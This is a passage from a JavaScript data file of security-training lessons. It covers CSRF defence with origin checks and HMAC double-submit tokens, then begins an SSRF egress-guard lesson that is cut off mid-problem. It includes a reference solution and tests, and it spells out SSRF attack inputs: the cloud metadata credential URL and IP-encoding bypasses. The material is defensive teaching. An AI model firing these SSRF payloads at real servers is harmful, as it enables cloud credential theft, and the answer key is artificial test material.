    {
      id: 'sec-37',
      title: 'CSRF Defense: Origin Header & HMAC Double-Submit Validator',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Layered Cross-Site Request Forgery Defense</h4>
<p>Modern browsers send <code>Origin</code> on every cross-site fetch/form POST, and setting <code>SameSite=Lax</code> helps—but older clients, subdomain takeovers, and top-level POST quirks still demand layered server-side CSRF defense:</p>
<ol>
  <li><strong>Fetch Metadata / Origin Verification:</strong> Verify <code>Origin</code> matches your trusted site origin on mutating HTTP verbs (<code>POST</code>, <code>PUT</code>, <code>PATCH</code>, <code>DELETE</code>).</li>
  <li><strong>Signed Double-Submit CSRF Token:</strong> Store <code>nonce.hmac(secret, sessionId + ':' + nonce)</code> in a cookie AND require an identical value in a custom HTTP header (<code>X-CSRF-Token</code>). Because cross-origin forms cannot set custom headers or read cookies, and cookie tossing cannot forge the HMAC bound to <code>sessionId</code>, both vectors fail!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Native CSRFToken Session Validation on Client Actions & Custom BFFs',
        explanation: 'Mendix runtime attaches session-bound csrftoken values to client POST requests automatically; Node/Next.js BFF layers replicate this via Origin verification + HMAC-signed double-submit tokens.'
      },
      interviewQuestion: {
        targetFirms: 'Cloudflare, Stripe, Vercel, Meta',
        question: 'Why can a naive Double-Submit Cookie (without HMAC binding to sessionId) be bypassed on shared subdomains, and how does signing fix it?',
        whatInterviewerExpects: 'A compromised sibling subdomain (blog.example.com) can toss an arbitrary csrf=evil cookie with Domain=.example.com into the victim browser and submit a matching value. Binding HMAC(secret, sessionId + ":" + nonce) prevents forging a token valid for the victim session.',
        trapToAvoid: 'Comparing cookie === header with === instead of cryptographic binding or allowing POST bypass when Origin is missing.',
        modelAnswer: '<p>Plain double-submit cookies trust any matching string in cookie + form field, allowing a sibling subdomain to overwrite the cookie (cookie tossing). Binding the token with an HMAC over <code>sessionId + ":" + nonce</code> ensures only tokens minted for that exact authenticated session validate cleanly.</p>'
      },
      beginnerGuide: [
        "<h4>Why Layered CSRF Defense Exists</h4>",
        "<p>Suppose you are logged into <code>nexustrade.io</code> with an <code>HttpOnly</code> session cookie. Then in another tab you visit a shady blog that silently submits a hidden HTML form <code>POST https://nexustrade.io/api/wire</code>. Because browsers automatically attach cookies to requests sent to <code>nexustrade.io</code>, the bank executes the wire transfer unless the server verifies the request genuinely originated from your own UI!</p>",
        "<h4>Why <code>SameSite</code> Alone Isn't Enough</h4>",
        "<p><code>SameSite=Lax</code> helps on cross-site POSTs, yet sibling subdomains (<code>blog.nexustrade.io</code>) are still considered <strong>same-site</strong>! If an attacker compromises a marketing subdomain, they can toss fake cookies onto <code>.nexustrade.io</code> and bypass naive double-submit CSRF checks unless the token is cryptographically bound to the user's session via HMAC.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Allow safe read methods cleanly:</strong> <code>GET</code>, <code>HEAD</code>, and <code>OPTIONS</code> must never mutate state and pass safely.</li>",
        "  <li><strong>Verify Origin / Fetch Metadata on state changes:</strong> For <code>POST/PUT/PATCH/DELETE</code>, check <code>Origin</code> (or <code>Sec-Fetch-Site</code>) against your exact allowed origin when present.</li>",
        "  <li><strong>Verify HMAC Double-Submit CSRF Token:</strong> Compare the submitted header/form token against the CSRF cookie in constant time AND verify its HMAC proves it was minted for THIS exact <code>sessionId</code>!</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Runtime automatically attaches a session-bound <code>csrftoken</code> to built-in client XAS requests. However, custom Published REST services that accept browser cookies MUST explicitly implement Origin + HMAC double-submit CSRF validation.",
        inFullStack: "Full-stack BFFs enforce three layers on mutations: <code>SameSite=Lax/Strict</code> cookies, strict <code>Origin</code> / <code>Sec-Fetch-Site</code> validation, and HMAC-signed CSRF tokens bound to the active session ID.",
        mentalBridge: "<code>HttpOnly</code> stops XSS from reading cookies, while CSRF defense stops other websites from tricking the browser into spending cookies."
      },
      realtimeExample: {
        title: "NexusTrade Express State-Mutation CSRF Middleware",
        scenario: "Every state-changing <code>POST/PATCH/DELETE</code> hitting NexusTrade's BFF validates <code>Origin</code> + <code>Sec-Fetch-Site</code> and verifies the session-bound HMAC CSRF header against the cookie in constant time.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function csrfProtect(req, res, next) {",
          "  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next();",
          "",
          "  const origin = req.headers.origin;",
          "  if (origin && origin !== 'https://app.nexustrade.io') {",
          "    return res.status(403).json({ error: 'CSRF_BAD_ORIGIN' });",
          "  }",
          "  const headerTok = String(req.headers['x-csrf-token'] || '');",
          "  const cookieTok = String(req.cookies['__Host-csrf'] || '');",
          "  const [nonce, sig] = headerTok.split('.');",
          "  if (!nonce || !sig || headerTok !== cookieTok) {",
          "    return res.status(403).json({ error: 'CSRF_TOKEN_MISSING' });",
          "  }",
          "  const expected = crypto.createHmac('sha256', process.env.CSRF_SECRET)",
          "    .update(`${req.sessionId}:${nonce}`).digest('hex');",
          "  const a = Buffer.from(sig), b = Buffer.from(expected);",
          "  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {",
          "    return res.status(403).json({ error: 'CSRF_INVALID_HMAC' });",
          "  }",
          "  next();",
          "}"
        ].join('\n'),
        walkthrough: "Binding <code>req.sessionId</code> inside the HMAC ensures a compromised sibling subdomain cannot invent its own cookie/header pair for the victim's session, while <code>Origin</code> validation catches cross-origin browser submissions immediately."
      },
      interviewQuestions: [
        {
          targetFirms: "Cloudflare, Stripe, Vercel, Meta",
          question: "Why can a naive Double-Submit Cookie (without HMAC binding to sessionId) be bypassed on shared subdomains, and how does signing fix it?",
          whatInterviewerExpects: "A compromised sibling subdomain (blog.example.com) can toss an arbitrary csrf=evil cookie with Domain=.example.com into the victim browser and submit a matching value. Binding HMAC(secret, sessionId + \":\" + nonce) prevents forging a token valid for the victim session.",
          trapToAvoid: "Comparing cookie === header with === instead of cryptographic binding or allowing POST bypass when Origin is missing.",
          modelAnswer: "<p>Plain double-submit cookies trust any matching string in cookie + form field, allowing a sibling subdomain to overwrite the cookie (cookie tossing). Binding the token with an HMAC over <code>sessionId + \":\" + nonce</code> ensures only tokens minted for that exact authenticated session validate cleanly.</p>"
        },
        {
          targetFirms: "Cloudflare, Stripe, Vercel",
          question: "Why does requiring a custom header like <code>X-Requested-With</code> or <code>Content-Type: application/json</code> help against classic HTML form CSRF, yet still require full CSRF validation when CORS is present?",
          whatInterviewerExpects: "Classic HTML forms cannot send custom headers or <code>application/json</code> without triggering a CORS preflight OPTIONS check—UNLESS CORS misconfiguration allows that origin or an older Flash/browser quirk sends <code>text/plain</code> JSON! Explicit Origin + HMAC tokens remain essential.",
          trapToAvoid: "Relying solely on <code>Content-Type: application/json</code> without checking the header strictly (many Express servers parse text or permissive CORS exposes preflight).",
          modelAnswer: "<p>Cross-origin HTML forms only send simple content types (<code>form-urlencoded</code>, <code>multipart/form-data</code>, <code>text/plain</code>) and cannot attach custom headers without a CORS preflight. However, a server that omits strict <code>Content-Type</code> validation or misconfigures CORS still leaks mutations—so always verify <code>Origin</code> + session-bound HMAC CSRF tokens explicitly.</p>"
        },
        {
          targetFirms: "Meta, Google",
          question: "How do modern <code>Sec-Fetch-Site</code> Fetch Metadata headers simplify CSRF protection in contemporary browsers?",
          whatInterviewerExpects: "<code>Sec-Fetch-Site</code> is browser-controlled (<code>same-origin</code>, <code>same-site</code>, <code>cross-site</code>, <code>none</code>) and cannot be spoofed by page JavaScript; rejecting <code>cross-site</code> state-changing requests blocks cross-origin CSRF cleanly at the gateway.",
          trapToAvoid: "Blocking requests when <code>Sec-Fetch-Site</code> is absent from legitimate non-browser API clients using bearer tokens.",
          modelAnswer: "<p>Modern browsers attach forbidden Fetch Metadata headers like <code>Sec-Fetch-Site</code> automatically. Rejecting <code>Sec-Fetch-Site: cross-site</code> on cookie-authenticated mutations immediately kills cross-origin CSRF, while pairing with HMAC CSRF tokens protects against compromised same-site subdomains and older browsers.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>validateCsrfDefense(request, secret)</code> using provided <code>_hmacSha256Hex</code>.</p>
<ul>
  <li><code>request</code>: <code>{ method, origin, expectedOrigin, sessionId, cookieToken, headerToken }</code></li>
  <li>Safe methods (<code>GET</code>, <code>HEAD</code>, <code>OPTIONS</code>) immediately return <code>{ allowed: true, reason: 'SAFE_METHOD' }</code>.</li>
  <li>For mutating methods:
    <ol>
      <li>Require <code>request.origin === request.expectedOrigin</code> (else <code>'ORIGIN_MISMATCH'</code>).</li>
      <li>Constant-time verify <code>request.cookieToken</code> and <code>request.headerToken</code> are non-empty, equal, and split as <code>nonce.sigHex</code> (exactly 2 parts).</li>
      <li>Constant-time verify <code>sigHex === _hmacSha256Hex(secret, request.sessionId + ':' + nonce)</code> (else <code>'INVALID_CSRF_SIGNATURE'</code>).</li>
    </ol>
  </li>
</ul>`,
      functionName: 'validateCsrfDefense',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

/**
 * @param {Object} request
 * @param {string} secret
 */
function validateCsrfDefense(request, secret) {
  // Implement Origin + signed double-submit CSRF validator
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

function validateCsrfDefense(request, secret) {
  const method = String((request && request.method) || 'GET').toUpperCase();
  if (method === 'GET' || method === 'HEAD' || method === 'OPTIONS') {
    return { allowed: true, reason: 'SAFE_METHOD' };
  }
  if (!request.origin || request.origin !== request.expectedOrigin) {
    return { allowed: false, reason: 'ORIGIN_MISMATCH' };
  }
  const ctEqual = (a, b) => {
    if (typeof a !== 'string' || typeof b !== 'string' || !a || !b) return false;
    let d = a.length ^ b.length;
    const m = Math.max(a.length, b.length);
    for (let i = 0; i < m; i++) d |= a.charCodeAt(i % a.length) ^ b.charCodeAt(i % b.length);
    return d === 0;
  };
  if (!ctEqual(request.cookieToken, request.headerToken)) {
    return { allowed: false, reason: 'DOUBLE_SUBMIT_MISMATCH' };
  }
  const parts = request.headerToken.split('.');
  if (parts.length !== 2 || !parts[0] || !parts[1]) {
    return { allowed: false, reason: 'INVALID_CSRF_SIGNATURE' };
  }
  const expectedSig = _hmacSha256Hex(secret, request.sessionId + ':' + parts[0]);
  if (!ctEqual(parts[1], expectedSig)) {
    return { allowed: false, reason: 'INVALID_CSRF_SIGNATURE' };
  }
  return { allowed: true, reason: 'CSRF_VERIFIED' };
}`,
      hints: [
        'Require both <code>Origin</code> exact equality AND constant-time double-submit equality on mutating verbs.',
        'Sign <code>sessionId + ":" + nonce</code> inside the token so cookie-tossing attackers cannot bind arbitrary tokens to another user session.'
      ],
      tests: [
        {
          description: 'Approves authentic POST carrying matching Origin and session-bound HMAC token',
          input: [
            {
              method: 'POST',
              origin: 'https://app.nexustrade.io',
              expectedOrigin: 'https://app.nexustrade.io',
              sessionId: 'sess-abc',
              cookieToken: 'nonce-777.6a4b7a8fce5a00469869d61d987fa42a1c982cfb035c6d9cc9b8997f53d55a70',
              headerToken: 'nonce-777.6a4b7a8fce5a00469869d61d987fa42a1c982cfb035c6d9cc9b8997f53d55a70'
            },
            'csrf-secret-1'
          ],
          expected: { allowed: true, reason: 'CSRF_VERIFIED' }
        },
        {
          description: 'Rejects forged CSRF token bound to wrong session (subdomain cookie-tossing defense)',
          input: [
            {
              method: 'POST',
              origin: 'https://app.nexustrade.io',
              expectedOrigin: 'https://app.nexustrade.io',
              sessionId: 'sess-victim',
              cookieToken: 'nonce-777.6a4b7a8fce5a00469869d61d987fa42a1c982cfb035c6d9cc9b8997f53d55a70',
              headerToken: 'nonce-777.6a4b7a8fce5a00469869d61d987fa42a1c982cfb035c6d9cc9b8997f53d55a70'
            },
            'csrf-secret-1'
          ],
          expected: { allowed: false, reason: 'INVALID_CSRF_SIGNATURE' }
        },
        {
          description: 'Blocks cross-origin POST before even accepting token',
          input: [
            {
              method: 'DELETE',
              origin: 'https://evil.com',
              expectedOrigin: 'https://app.nexustrade.io',
              sessionId: 'sess-abc',
              cookieToken: 'x',
              headerToken: 'x'
            },
            'csrf-secret-1'
          ],
          expected: { allowed: false, reason: 'ORIGIN_MISMATCH' }
        }
      ]
    },
    {
      id: 'sec-38',
      title: 'SSRF Defense: Private IPv4, Cloud IMDS & IPv6-Mapped Guard',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Preventing Server-Side Request Forgery (SSRF, OWASP A10)</h4>
<p>Whenever a backend fetches user-supplied URLs (webhook callbacks, link previews, PDF generators), naive regex filters checking <code>!url.includes("localhost")</code> get bypassed instantly via:</p>
<ul>
  <li><strong>AWS/GCP/Azure Cloud IMDS:</strong> <code>169.254.169.254</code> steals IAM instance temporary credentials!</li>
  <li><strong>IPv6-Mapped IPv4 Addresses:</strong> <code>::ffff:127.0.0.1</code> or hex-encoded <code>::ffff:7f00:0001</code> reaches loopback!</li>
  <li><strong>RFC 1918 &amp; CGNAT Ranges:</strong> <code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, <code>192.168.0.0/16</code>, <code>100.64.0.0/10</code>, plus <code>0.0.0.0/8</code> and <code>fc00::/7</code> ULA / <code>fe80::/10</code> link-local!</li>
</ul>
<p>Always resolve DNS first, validate the resolved IP right before opening the socket (preventing DNS Rebinding TOCTOU!), and disable HTTP redirects to internal targets.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Outbound Call REST Action Egress Guard for Customer Webhooks',
        explanation: 'Customer-configured webhook URLs in Mendix MUST resolve and inspect target IPs against private RFC 1918 + 169.254.169.254 IMDS CIDR blocks before connecting.'
      },
      interviewQuestion: {
        targetFirms: 'Capital One, AWS, Cloudflare, Stripe',
        question: 'Explain two major SSRF bypasses against URL string filters (IPv6-mapped IPv4 & DNS rebinding) and how production webhook dispatchers defeat them.',
        whatInterviewerExpects: '(1) IPv6-mapped ::ffff:169.254.169.254 or octal/hex encodings bypass naive "127."/"169.254." string checks; (2) DNS Rebinding returns a public IP on validation lookup then switches TTL=0 to 127.0.0.1 on fetch. Defeat via validating the parsed canonical resolved IP right at connect() socket time + disabling redirects.',
        trapToAvoid: 'Checking domain strings before DNS resolution instead of inspecting the resolved socket IP bytes.',
        modelAnswer: '<p>URL string checks fail against octal/hex IP encodings, IPv6-mapped IPv4 (<code>::ffff:7f00:1</code>), HTTP 302 redirects, and <strong>DNS Rebinding</strong> (attacker DNS alternates public IP then <code>169.254.169.254</code>). Production SSRF defenses pin DNS resolution at the HTTP socket hook, decode both IPv4 and IPv6-mapped ranges into numeric octets, deny all private/loopback/link-local/CGNAT CIDRs, and reject unsafe redirects.</p>'
      },
      beginnerGuide: [
        "<h4>Why SSRF (Server-Side Request Forgery) Defense Exists</h4>",
        "<p>Suppose NexusTrade lets institutional clients register a webhook URL (<code>https://client.com/hook</code>) or fetch a company logo from a URL. If an attacker enters <code>http://169.254.169.254/latest/meta-data/iam/security-credentials/</code> instead, your cloud server fetches that internal AWS metadata IP on its own private VPC network—and hands your server's AWS IAM admin keys straight to the attacker!</p>",
        "<h4>Real-World Breaches &amp; Clever IP Bypasses</h4>",
        "<p>In the infamous 2019 Capital One breach, an SSRF vulnerability extracted AWS IAM credentials from <code>169.254.169.254</code> and exposed 100M+ records! Attackers routinely bypass naive string filters like <code>!url.includes(\"127.0.0.1\")</code> using:</p>",
        "<ul>",
        "  <li><strong>IPv6-mapped IPv4:</strong> <code>::ffff:127.0.0.1</code> or hex <code>::ffff:7f00:1</code></li>",
        "  <li><strong>Private RFC 1918 &amp; CGNAT:</strong> <code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, <code>192.168.0.0/16</code>, <code>100.64.0.0/10</code></li>",
        "  <li><strong>Cloud IMDS &amp; Loopback:</strong> <code>169.254.0.0/16</code>, <code>127.0.0.0/8</code>, <code>0.0.0.0/8</code>, IPv6 <code>::1</code>, <code>fc00::/7</code>, <code>fe80::/10</code></li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Parse and canonicalize the resolved IP address—never trust raw URL strings:</strong> Convert IPv4 dotted quads (or IPv6-mapped <code>::ffff:...</code> dotted or hex forms) into exact 32-bit unsigned integers / octets.</li>",
        "  <li><strong>Block every non-public CIDR range fail-closed:</strong> Reject loopback, RFC 1918 private, link-local IMDS (<code>169.254/16</code>), CGNAT, multicast/reserved, and private IPv6 ranges (<code>::1</code>, ULA <code>fc00::/7</code>, link-local <code>fe80::/10</code>).</li>",
        "  <li><strong>Pin DNS at connect time &amp; disable unsafe redirects:</strong> Validate the resolved IP right inside the TCP socket lookup hook so DNS Rebinding or 302 redirects cannot pivot internally!</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix \"Call REST Service\" microflow actions calling user-configured webhook URLs do NOT block internal cloud metadata or private VPC IPs by default. Always route outbound customer webhooks through an egress proxy or validate the DNS-resolved IP against private CIDRs in a custom Java Action before connecting.",
        inFullStack: "Full-stack Node.js services attach custom <code>lookup</code> hooks on <code>http/https.Agent</code> (or <code>undici</code> dispatcher / Squid egress proxy) verifying the resolved socket IP against private/IMDS CIDRs and disabling automatic redirects.",
        mentalBridge: "SSRF turns your server into an attacker's proxy inside your own firewall—inspect the exact numeric IP bytes right before opening the TCP socket, and treat <code>169.254.169.254</code> like nuclear waste."
      },
      realtimeExample: {
        title: "NexusTrade Webhook Dispatcher Custom DNS-Pinning Agent",
        scenario: "When NexusTrade dispatches trade alerts to customer-configured webhook URLs, a custom Node <code>https.Agent</code> lookup wrapper validates the resolved IP against private/IMDS ranges right before socket connection and disables HTTP redirects.",
        code: [
          "import dns from 'node:dns';",
          "import net from 'node:net';",
          "",
          "export function safePinnedLookup(hostname, opts, cb, validateIpFn) {",
          "  dns.lookup(hostname, { all: false }, (err, address, family) => {",
          "    if (err) return cb(err);",
          "    const verdict = validateIpFn(address);",
          "    if (!verdict.allowed) {",
          "      return cb(new Error(`SSRF_BLOCKED_${verdict.reason}:${address}`));",
          "    }",
          "    return cb(null, address, family);",
          "  });",
          "}",
          "// Also pass redirect: 'error' in fetch() so 302 -> http://169.254.169.254 cannot bypass!"
        ].join('\n'),
        walkthrough: "Validating inside the socket <code>lookup</code> callback eliminates the classic TOCTOU window in <strong>DNS Rebinding</strong> (where resolving first and calling <code>fetch()</code> 5ms later gets a second malicious DNS answer pointing to <code>127.0.0.1</code>)."
      },
      interviewQuestions: [
        {
          targetFirms: "Capital One, AWS, Cloudflare, Stripe",
          question: "Explain two major SSRF bypasses against URL string filters (IPv6-mapped IPv4 & DNS rebinding) and how production webhook dispatchers defeat them.",
          whatInterviewerExpects: "(1) IPv6-mapped ::ffff:169.254.169.254 or octal/hex encodings bypass naive \"127.\"/\"169.254.\" string checks; (2) DNS Rebinding returns a public IP on validation lookup then switches TTL=0 to 127.0.0.1 on fetch. Defeat via validating the parsed canonical resolved IP right at connect() socket time + disabling redirects.",
          trapToAvoid: "Checking domain strings before DNS resolution instead of inspecting the resolved socket IP bytes.",
          modelAnswer: "<p>URL string checks fail against octal/hex IP encodings, IPv6-mapped IPv4 (<code>::ffff:7f00:1</code>), HTTP 302 redirects, and <strong>DNS Rebinding</strong> (attacker DNS alternates public IP then <code>169.254.169.254</code>). Production SSRF defenses pin DNS resolution at the HTTP socket hook, decode both IPv4 and IPv6-mapped ranges into numeric octets, deny all private/loopback/link-local/CGNAT CIDRs, and reject unsafe redirects.</p>"
        },
        {
          targetFirms: "Capital One, AWS, Cloudflare",
          question: "Besides application-level IP filtering, what AWS-native control stops SSRF from stealing EC2/ECS IAM credentials at <code>169.254.169.254</code>?",
          whatInterviewerExpects: "Enforcing <strong>IMDSv2</strong> (which requires a <code>PUT /latest/api/token</code> with <code>X-aws-ec2-metadata-token-ttl-seconds</code> header before reading metadata, blocking simple GET SSRF and reverse proxies via hop-limit=1).",
          trapToAvoid: "Leaving AWS EC2 instances on legacy IMDSv1 or relying solely on regex filters.",
          modelAnswer: "<p><strong>IMDSv2</strong> defeats simple GET-based SSRF by requiring a session token minted via an HTTP <code>PUT</code> carrying custom header <code>X-aws-ec2-metadata-token-ttl-seconds</code> (plus setting IP hop limit to 1 so containers/proxies cannot forward it). Combine IMDSv2 with dedicated outbound egress proxies that have zero VPC access.</p>"
        },
        {
          targetFirms: "Stripe, Google",
          question: "How do attackers bypass naive <code>new URL(url).hostname</code> SSRF checks using non-standard IP notations like decimal, octal, or <code>0.0.0.0</code>?",
          whatInterviewerExpects: "Browsers/OS resolvers parse <code>http://2130706433</code> (decimal), <code>http://0177.0.0.1</code> (octal), and <code>http://0.0.0.0</code> as loopback <code>127.0.0.1</code>! Always resolve via DNS or parse strictly after canonicalizing and block <code>0.0.0.0/8</code> too.",
          trapToAvoid: "Checking only standard dotted-decimal strings like <code>127.0.0.1</code>.",
          modelAnswer: "<p>C library <code>inet_aton</code> / OS resolvers interpret decimal integers (<code>2130706433</code>), octal (<code>0177.0.0.1</code>), and shorthand (<code>127.1</code>) as <code>127.0.0.1</code>, and Linux routes <code>0.0.0.0</code> directly to localhost! Always inspect the canonical resolved IP bytes at socket connect time and reject <code>0.0.0.0/8</code> alongside <code>127.0.0.0/8</code>.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>validateOutboundFetchIp(ipAddress)</code>.</p>
<ul>
